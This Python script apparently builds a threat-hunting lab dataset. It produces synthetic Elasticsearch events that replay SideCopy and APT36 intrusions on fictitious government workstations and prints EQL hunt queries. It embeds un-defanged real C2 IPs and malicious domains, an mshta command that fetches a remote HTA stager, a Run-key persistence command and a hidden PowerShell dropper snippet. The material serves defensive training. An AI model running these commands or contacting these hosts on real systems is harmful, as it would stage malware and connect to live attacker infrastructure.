#!/usr/bin/env python3
"""SideCopy / APT36 (Transparent Tribe) add-on dataset for the lab.

Recreates the campaigns from the Seqrite blog "Pakistani APTs Escalate
Attacks on Indian Gov." (24 Apr 2024) using the published IOCs:
compromised domains, C2 IP/ports, dropped file names and MD5 hashes.

Two new fictitious government workstations are added to the fleet:
  WS-GOV-01  SideCopy chain   LNK -> mshta -> HTA stagers -> AllaKore RAT
  WS-GOV-02  APT36 chain      XLAM maldoc -> macro -> Crimson RAT

Realistic background noise is generated for both hosts, and all events
are appended to the existing lab index so ClickFix and APT telemetry can
be hunted together. Nothing here is executed; only synthetic events.
"""
import json
import time
from datetime import datetime, timedelta, timezone

from lab_common import *  # noqa: F401,F403  (hosts, tokens, event builders)
from generate import MAPPING, workstation_day, http  # reuse lab machinery

# ---------------------------------------------------------------------------
# IOCs from the Seqrite blog (un-defanged for indexing/hunting)
# ---------------------------------------------------------------------------
SIDE_DOM, SIDE_IP = "revivelife.in", "151.106.97.183"
HTA1 = f"https://{SIDE_DOM}/assets/js/other/new/jfhdsjfh34frjkfs23432.hta"
HTA2 = f"https://{SIDE_DOM}/assets/js/other/grant/32476sdfsdafgsdcsd3476328.hta"
HTA3 = f"https://{SIDE_DOM}/assets/js/support/i/index.php"
AK_C2_IP = "164.68.102.44"          # AllaKore RAT C2 (Contabo, DE)
AK_C2_HOST = "vmi1701584.contaboserver.net"
AK_PORT_ISSAS, AK_PORT_QUICK = 6663, 9828
CR_C2_IP = "204.44.124.134"         # Crimson RAT C2 (QuadraNet, US)
CR_PORTS = (9149, 15597, 18518, 26791, 28329)

M5 = {
    "jfhdsjfh.hta": "6cdc79655e9866e31f6c901d0a05401d",
    "hta.dll": "1e5285ee087c0d73c76fd5b0b7bc787c",
    "flutter.hta": "dbf196ccb2fe4b6fb01f93a603056e55",
    "plugins.hta": "37b10e4ac08534ec36a59be0009a63b4",
    "quick.exe": "71b285c8903bb38d16d97c1042cbeb92",
    "issas.exe": "76ca50a71e014aa2d089fed1251bf6cd",
    "msdr.dll": "abeaa649bd3d8b9e04a3678b86d13b6b",
    "braveservice.dll": "b3a5e819e3cf9834a6b33c606fc50289",
    "decoy": "30796f8fb6a8ddc4432414be84b8a489",
    "dgms.xlam": "afb24ec01881b91c220fec8bb2f53291",
    "oleObject1.bin": "7bb8f92770816f488f3a8f6fe25e71a7",
    "oleObject2.bin": "303b75553c5df52af087b5b084d50f98",
    "crimson.exe": "898df40a8f2a6702c0be059f513fab9d",
}

MSHTA = r"C:\Windows\System32\mshta.exe"
RUNDLL32 = r"C:\Windows\System32\rundll32.exe"
DECOY_PDF = "Grant_of_Risk_and_HardShip_Allowances_Mar_24.pdf"

CRIMSON_DROP = r"""$ErrorActionPreference='SilentlyContinue'
$b1 = [Convert]::FromBase64String($env:x1)
$b2 = [Convert]::FromBase64String($env:x2)
[IO.File]::WriteAllBytes("$env:TEMP\oleObject1.bin", $b1)
[IO.File]::WriteAllBytes("$env:TEMP\oleObject2.bin", $b2)
Expand-Archive "$env:TEMP\pack.zip" -DestinationPath "$env:TEMP\crim" -Force
Copy-Item "$env:TEMP\crim\mulhiar tarsnib.exe" "$env:USERPROFILE\Documents\mulhiar tarsnib.scr" -Force
New-Item -ItemType Directory -Path "$env:APPDATA\Meta-4821" -Force | Out-Null
Copy-Item "$env:TEMP\crim\mulhiar tarsnib.png" "$env:APPDATA\Meta-4821\mulhiar tarsnib.png" -Force
Start-Process "$env:USERPROFILE\Documents\mulhiar tarsnib.scr" -WindowStyle Hidden"""

HUNTS = """
Suggested EQL hunts (Kibana > Discover > EQL, last 7 days):

  process where process.name == "mshta.exe"
    and process.command_line like "*revivelife.in*"

  sequence by host.name with maxspan=10m
    [file where file.path like "C:\\\\Users\\\\Public\\\\*"]
    [process where process.name in ("issas.exe", "quick.exe")]
    [network where destination.ip == "164.68.102.44"]

  registry where registry.path like "*CurrentVersion\\\\Run" and
    registry.value in ("issas", "quick")

  network where destination.port in (6663, 9828, 9149, 15597, 18518, 26791, 28329)

  process where process.parent.name in ("EXCEL.EXE", "WINWORD.EXE") and
    process.name in ("powershell.exe", "cmd.exe")

  file where file.path like "*Mahesh Chand*"

  dns where dns.question.name in ("revivelife.in", "smokeworld.in",
    "vparking.online", "juichangchi.online", "vmi1701584.contaboserver.net")
"""


# ---------------------------------------------------------------------------
# The two new fictitious victims (Indian government office)
# ---------------------------------------------------------------------------
GOV1 = {"name": "WS-GOV-01", "ip": "10.10.20.58", "user": "rsharma", "server": False,
        "sid": "S-1-5-21-3623811015-3361044348-30300820-2201", "browser": "chrome"}
GOV2 = {"name": "WS-GOV-02", "ip": "10.10.20.59", "user": "pverma", "server": False,
        "sid": "S-1-5-21-3623811015-3361044348-30300820-2202", "browser": "msedge"}


def tag_proc_md5(md5):
    """Attach an article MD5 to the Sysmon event of the last ev_start call."""
    e = EVENTS[-2]  # Sysmon Event ID 1; Security 4688 is the newest event
    e["process"]["hash"]["md5"] = md5
    e["winlog"]["event_data"]["Hashes"] += ",MD5=" + md5.upper()


def tag_file_md5(md5):
    e = EVENTS[-1]
    e["file"]["hash"] = {"md5": md5}


def b64ish(n=96):
    return "".join(rnd.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/")
                   for _ in range(n)) + "=="


# ---------------------------------------------------------------------------
# SideCopy campaign: LNK -> mshta -> HTA stagers -> AllaKore RAT (WS-GOV-01)
# ---------------------------------------------------------------------------
def build_sidecopy(day_procs):
    A = "attack"
    v = GOV1
    day = (T0 + timedelta(days=1)).date()
    explorer = day_procs[(v["name"], day)][0]
    home = rf"C:\Users\{v['user']}"
    temp = home + r"\AppData\Local\Temp"
    dl = home + r"\Downloads"
    hp = r"C:\ProgramData\HP"
    base = datetime(day.year, day.month, day.day, 10, 7, tzinfo=timezone.utc)

    def at(m, s=0):
        return base + timedelta(minutes=m, seconds=s, milliseconds=rnd.randint(0, 900))

    # T+0  spear-phish: archive with a double-extension LNK bait
    outl = proc(v, "outlook", parent=explorer)
    ev_start(at(0) - timedelta(minutes=2), outl, A, security=False)
    zip_path = dl + "\\" + DECOY_PDF + ".zip"
    lnk_path = dl + "\\" + DECOY_PDF + ".lnk"
    ev_file(at(0), outl, zip_path, 846231, A)
    z7 = proc(v, "7zfm", f'"{EXE["7zfm"]}" {zip_path}', parent=explorer)
    ev_start(at(1), z7, A)
    ev_file(at(1, 5), z7, lnk_path, 1541, A)

    # T+2  LNK abuse: mshta runs the remote stage-1 HTA (T1218.005)
    m1 = proc(v, MSHTA, f"{MSHTA} {HTA1}", parent=explorer)
    ev_start(at(2), m1, A)
    ev_dns(at(2, 2), m1, SIDE_DOM, SIDE_IP, A)
    ev_net(at(2, 3), m1, SIDE_IP, 443, SIDE_DOM, A)
    ev_proxy(at(2, 4), v, "GET", HTA1, 200, 640, rnd.randint(90000, 110000), UA_OLD, SIDE_IP, A)

    # T+2  stage 1 drops decoy, embedded hta.dll and the "Mahesh Chand" files
    ev_file(at(2, 10), m1, temp + r"\hta.dll", 305664, A)
    tag_file_md5(M5["hta.dll"])
    ev_file(at(2, 12), m1, temp + "\\" + DECOY_PDF, 923411, A)
    tag_file_md5(M5["decoy"])
    for i, nm in enumerate(("Mahesh Chand.txt", "Mahesh Chand_5f2.txt", "mc_778842.txt")):
        ev_file(at(2, 14 + i), m1, rf"{temp}\{nm}", rnd.randint(20, 90), A)

    # T+2.3  hta.dll runs in memory and fetches both stage-2 HTA files
    rdl = proc(v, RUNDLL32, f'{RUNDLL32} "{temp}\\hta.dll",DllMain', parent=m1)
    ev_start(at(2, 20), rdl, A)
    for i, (url, save, md5) in enumerate(((HTA2, hp + r"\flutter.hta", M5["flutter.hta"]),
                                          (HTA3, hp + r"\plugins.hta", M5["plugins.hta"]))):
        ev_dns(at(3, i * 20), rdl, SIDE_DOM, SIDE_IP, A)
        ev_net(at(3, i * 20 + 1), rdl, SIDE_IP, 443, SIDE_DOM, A)
        ev_proxy(at(3, i * 20 + 2), v, "GET", url, 200, 610, rnd.randint(90000, 120000),
                 UA_OLD, SIDE_IP, A)
        ev_file(at(3, i * 20 + 4), rdl, save, rnd.randint(90000, 120000), A)
        tag_file_md5(md5)

    # T+4  stage-2 HTAs run locally and drop both AllaKore bundles
    m2 = proc(v, MSHTA, f'"{MSHTA}" "{hp}\\flutter.hta"', parent=rdl)
    ev_start(at(4), m2, A)
    m3 = proc(v, MSHTA, f'"{MSHTA}" "{hp}\\plugins.hta"', parent=rdl)
    ev_start(at(4, 30), m3, A)
    rats = []
    for i, (tag, parent, dll) in enumerate((("issas", m2, "braveservice.dll"),
                                            ("quick", m3, "msdr.dll"))):
        d = rf"C:\Users\Public\{tag}"
        exe = rf"{d}\{tag}.exe"
        ev_file(at(4, 40 + i * 6), parent, exe, 7340032 if tag == "issas" else 3355443, A)
        tag_file_md5(M5[tag + ".exe"])
        ev_file(at(4, 41 + i * 6), parent, rf"{d}\{dll}", rnd.randint(900000, 1100000), A)
        tag_file_md5(M5[dll])
        ev_file(at(4, 42 + i * 6), parent, rf"{d}\{tag}.bat", 121, A)
        rats.append((tag, exe, d))

    # T+5  Run-key persistence exactly as in the article, then launch
    issas_exe, quick_exe = rats[0][1], rats[1][1]
    regcmd = (f'{EXE["cmd"]} /c reg add "HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" '
              f'/V "issas" /t REG_SZ /F /D "{issas_exe}"')
    c1 = proc(v, "cmd", regcmd, parent=m2)
    ev_start(at(5), c1, A)
    ev_reg(at(5, 3), c1, RUNKEY, "issas", issas_exe, A)
    c2 = proc(v, "cmd", f'{EXE["cmd"]} /c "C:\\Users\\Public\\quick\\quick.bat"', parent=m3)
    ev_start(at(5, 6), c2, A)
    rat1 = proc(v, issas_exe, f'"{issas_exe}"', parent=c1, signed=False)
    ev_start(at(5, 10), rat1, A)
    tag_proc_md5(M5["issas.exe"])
    rat2 = proc(v, quick_exe, f'"{quick_exe}"', parent=c2, signed=False)
    ev_start(at(5, 14), rat2, A)
    tag_proc_md5(M5["quick.exe"])

    # T+6..  both AllaKore instances ping-pong with the same C2 on different ports
    end = base + timedelta(hours=4)
    t, n = at(6), 0
    while t < end:
        ev_net(jit(t), rat1, AK_C2_IP, AK_PORT_ISSAS, None, A)
        ev_net(jit(t, 0.5), rat2, AK_C2_IP, AK_PORT_QUICK, None, A)
        if n % 12 == 0:
            ev_dns(t, rat1, AK_C2_HOST, AK_C2_IP, A)
        t += timedelta(seconds=rnd.randint(55, 95))
        n += 1


# ---------------------------------------------------------------------------
# APT36 campaign: XLAM maldoc -> macro -> Crimson RAT (WS-GOV-02)
# ---------------------------------------------------------------------------
def build_apt36(day_procs):
    A = "attack"
    v = GOV2
    day = (T0 + timedelta(days=1)).date()
    explorer = day_procs[(v["name"], day)][0]
    home = rf"C:\Users\{v['user']}"
    temp = home + r"\AppData\Local\Temp"
    base = datetime(day.year, day.month, day.day, 15, 23, tzinfo=timezone.utc)

    def at(m, s=0):
        return base + timedelta(minutes=m, seconds=s, milliseconds=rnd.randint(0, 900))

    # T+0  spear-phishing maldoc arrives
    outl = proc(v, "outlook", parent=explorer)
    ev_start(at(0) - timedelta(minutes=3), outl, A, security=False)
    xlam = dl_path = home + r"\Downloads\Imp message from dgms.xlam"
    ev_file(at(0), outl, xlam, 418611, A)
    tag_file_md5(M5["dgms.xlam"])

    # T+1  victim enables the macro; Excel spawns a hidden decoder PowerShell
    xl = proc(v, "excel", f'"{EXE["excel"]}" "{xlam}"', parent=explorer)
    ev_start(at(1), xl, A)
    pscmd = f'"{PS_PATH}" -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -enc {b64ish()}'
    ps = proc(v, "powershell", pscmd, parent=xl)
    ev_start(at(1, 8), ps, A)
    ev_4104(at(1, 10), ps, CRIMSON_DROP, A)

    # T+1.3  base64 blobs decoded, Crimson RAT staged in Documents
    for i, nm in enumerate(("oleObject1.bin", "oleObject2.bin")):
        ev_file(at(1, 14 + i), ps, rf"{temp}\{nm}", rnd.randint(3000000, 4500000), A)
        tag_file_md5(M5[nm])
    scr = home + r"\Documents\mulhiar tarsnib.scr"
    ev_file(at(1, 20), ps, scr, 15728640, A)
    tag_file_md5(M5["crimson.exe"])
    ev_file(at(1, 22), ps, home + r"\AppData\Roaming\Meta-4821\mulhiar tarsnib.png", 40211, A)

    # decoy shown to the victim while the RAT starts
    ev_file(at(1, 30), xl, dl_path.replace(".xlam", ".xlam.xlsx"), 382114, A)
    rat = proc(v, scr, f'"{scr}"', parent=ps, signed=False)
    ev_start(at(1, 26), rat, A)
    tag_proc_md5(M5["crimson.exe"])

    # T+2..  Crimson RAT probes 5 ports on the same C2, then beacons
    end = base + timedelta(hours=2, minutes=30)
    t, n = at(2), 0
    while t < end:
        ev_net(jit(t), rat, CR_C2_IP, CR_PORTS[n % 5], None, A)
        t += timedelta(seconds=rnd.randint(70, 130))
        n += 1


# ---------------------------------------------------------------------------
# Background noise for the two new hosts (same model as the rest of the lab)
# ---------------------------------------------------------------------------
def build_gov_noise():
    days = [(T0 + timedelta(days=d)).date() for d in range(-2, 3)]
    day_procs = {}
    for h in (GOV1, GOV2):
        for day in days:
            day_procs[(h["name"], day)] = workstation_day(h, day)
    return days, day_procs


# ---------------------------------------------------------------------------
# Append to the existing lab index (never deletes the ClickFix dataset)
# ---------------------------------------------------------------------------
def load_append():
    if not http("GET", f"{ES_URL}/{INDEX}", ok404=True):
        http("PUT", f"{ES_URL}/{INDEX}", MAPPING)
        print(f"created index {INDEX}")
    before = http("GET", f"{ES_URL}/{INDEX}/_count")["count"]
    print(f"index holds {before} documents; appending {len(EVENTS)}")
    for i in range(0, len(EVENTS), 2000):
        chunk = EVENTS[i:i + 2000]
        body = "".join('{"index":{}}\n' + json.dumps(e, ensure_ascii=False) + "\n" for e in chunk)
        res = http("POST", f"{ES_URL}/{INDEX}/_bulk", body.encode("utf-8"), "application/x-ndjson")
        if res.get("errors"):
            bad = next(item["index"] for item in res["items"] if "error" in item["index"])
            raise RuntimeError(f"bulk indexing failed: {json.dumps(bad)[:600]}")
        print(f"  indexed {i + len(chunk)}/{len(EVENTS)}")
    http("POST", f"{ES_URL}/{INDEX}/_refresh")
    print("documents in index:", http("GET", f"{ES_URL}/{INDEX}/_count")["count"])


def ensure_data_view():
    try:
        if http("GET", f"{KIBANA_URL}/api/data_views/data_view/{INDEX}", ok404=True):
            print(f"Kibana data view for '{INDEX}' already exists")
            return
    except Exception:
        pass  # Kibana may still be starting; try to create it below
    body = {"data_view": {"id": INDEX, "title": INDEX, "name": "BsidesLab",
                          "timeFieldName": "@timestamp"}, "override": True}
    last = None
    for _ in range(30):
        try:
            http("POST", f"{KIBANA_URL}/api/data_views/data_view", body, headers={"kbn-xsrf": "true"})
            print(f"Kibana data view 'BsidesLab' ({INDEX}) is ready")
            return
        except Exception as exc:
            last = exc
            time.sleep(10)
    print(f"Could not ensure the data view ({last}); create it by hand (section 7).")


def main():
    print(f"SideCopy/APT36 add-on generator  seed={SEED}  T0={iso(T0)}")
    days, day_procs = build_gov_noise()
    build_sidecopy(day_procs)
    build_apt36(day_procs)
    cutoff = iso(NOW)
    EVENTS[:] = sorted((e for e in EVENTS if e["@timestamp"] <= cutoff), key=lambda e: e["@timestamp"])
    counts = {}
    for e in EVENTS:
        counts[e["event"]["module"]] = counts.get(e["event"]["module"], 0) + 1
    print(f"built {len(EVENTS)} events: {counts}")
    if DRY_RUN:
        print("DRY_RUN=1: nothing sent")
        return
    load_append()
    ensure_data_view()
    print(HUNTS)
    print("Done. Open Kibana > Discover, pick the BsidesLab data view, set the time range to the last 7 days.")


if __name__ == "__main__":
    main()
